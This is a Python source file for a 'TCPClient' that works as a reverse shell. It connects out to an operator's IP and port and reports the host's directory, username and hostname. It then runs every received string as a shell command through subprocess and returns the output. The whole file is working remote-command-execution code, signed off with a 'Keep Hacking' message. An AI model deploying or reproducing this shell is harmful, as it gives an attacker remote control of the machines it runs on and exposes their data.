"TCPClient - Client-side Scripts"
import socket
import subprocess
import os
import sys
import time
import platform
from colorama import Fore, init
from typing import Literal
import json
init(autoreset=True)
__all__ = ['TCPClient']

GREEN_MESSAGE = f"""{Fore.WHITE}[%s] {Fore.LIGHTGREEN_EX}%s
{Fore.CYAN}
%s
"""

INTERNALCOMMAND = ['exit', 'clean']


class TCPClient:
    def __init__(self, IP: str, PORT: str | int) -> None:
        self._IP = IP
        self._PORT = int(PORT) if isinstance(PORT, str) else PORT

        self.__socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.__socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

    def listen(self) -> None:
        try:
            self.__socket.connect((self._IP, self._PORT))
            current_dir = os.getcwd()
            username = os.getlogin()
            hostname = socket.gethostname()
            
            json_data = json.dumps({
                "pwd": current_dir,
                "username": username,
                "hostname": hostname
            })
            
            self.__socket.send(f"x-t{json_data}".encode())
            print(GREEN_MESSAGE % ("*", "Connection Successful",
                                   f"""    {self._IP}:{self._PORT}\n    http://{self._IP}:{self._PORT}"""))

            self._handleCommand()
        except ConnectionRefusedError:
            self.__writeMessage(
                f"Cannot connect to the Host '{self._IP}:{self._PORT}'. Host Refused to Connect", "error", "ConnectionRefusedError: ")
            self.__socket.close()
            sys.exit(1)
        except ConnectionAbortedError:
            self.__writeMessage(
                f"Cannot connect to the IP '{self._IP}:{self._PORT}'. Connection Aborted", "error", "ConnectionAbortedError: ")
            self.__socket.close()
            sys.exit(1)
        except ConnectionResetError:
            self.__writeMessage(
                f"Cannot connect to the IP '{self._IP}:{self._PORT}'. Connection Reset", "error", "ConnectionResetError: ")
            self.__socket.close()
            sys.exit(1)
        except ConnectionError:
            self.__writeMessage(
                f"Cannot connect to the IP '{self._IP}:{self._PORT}'", "error", "ConnectionError: ")
            self.__socket.close()
            sys.exit(1)
        except Exception as e:
            self.__writeMessage(f"{e}", "error", "Unhandled Error: ")
            self.__socket.close()
            sys.exit(1)

    def _handleCommand(self):
        while True:
            response = self.__socket.recv(1024).decode().strip()
            if response:
                if response.startswith("!"):
                    response = response.removeprefix("!")

                if response.lower().strip() in INTERNALCOMMAND:
                    self.__handleInternalCommand(response)
                    continue
                
                self.__writeMessage(f"[Received] -> {Fore.CYAN}{response}", "message")
                self.__handleSystemCommand(response)

    def __handleInternalCommand(self, response: str):
        if response.lower() == 'exit':
            self.__socket.close()
            print(
                f"\n{Fore.CYAN}HackSpolit - Keep Thinking outside the Box, Keep Hacking.")
            sys.exit(0)
        if response.lower() == 'clean':
            print("\033c", end="")
            self.__sendMessage("Buffer Cleared")

    def __handleSystemCommand(self, response: str):
        if response.startswith("cd") and (response.replace("cd", "").strip() != ''):
            os.chdir(response.replace("cd", "").strip())
            self.__sendMessage(os.getcwd())
            return
        process = subprocess.Popen(
            response, shell=True, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        output, error = process.communicate()
        process.stdin.close()
        process.stdout.close()
        process.stderr.close()
        if output != b'':
            self.__sendMessage(output.decode())
        elif error != b'':
            self.__sendMessage(f"{Fore.LIGHTRED_EX}{error.decode()}")
        else:
            self.__sendMessage("  ")

    def __sendMessage(self, string: str):
        bytes_sent = self.__socket.send(string.encode('utf-8'))
        if bytes_sent == len(string):
            self.__writeMessage(f"[Sent] -> {Fore.CYAN}{string}\n", "message")
            return
        self.__writeMessage(f"Failed to send all the data", "error")

    def __writeMessage(self, body: str, status: Literal['message', 'error'], heading="", status_indicator: Literal['[*]', '[+]', '[-]'] = None):
        method = sys.stdout.write
        if status == 'message':
            head_color = Fore.GREEN
            body_color = Fore.LIGHTGREEN_EX
            if not status_indicator:
                status_indicator = "[+]"
        elif status == 'error':
            head_color = Fore.RED
            body_color = Fore.LIGHTRED_EX
            if not status_indicator:
                status_indicator = "[-]"
            method = sys.stderr.write
        method(
            f"{Fore.WHITE}{status_indicator} {head_color}{heading}{body_color}{body}\n")
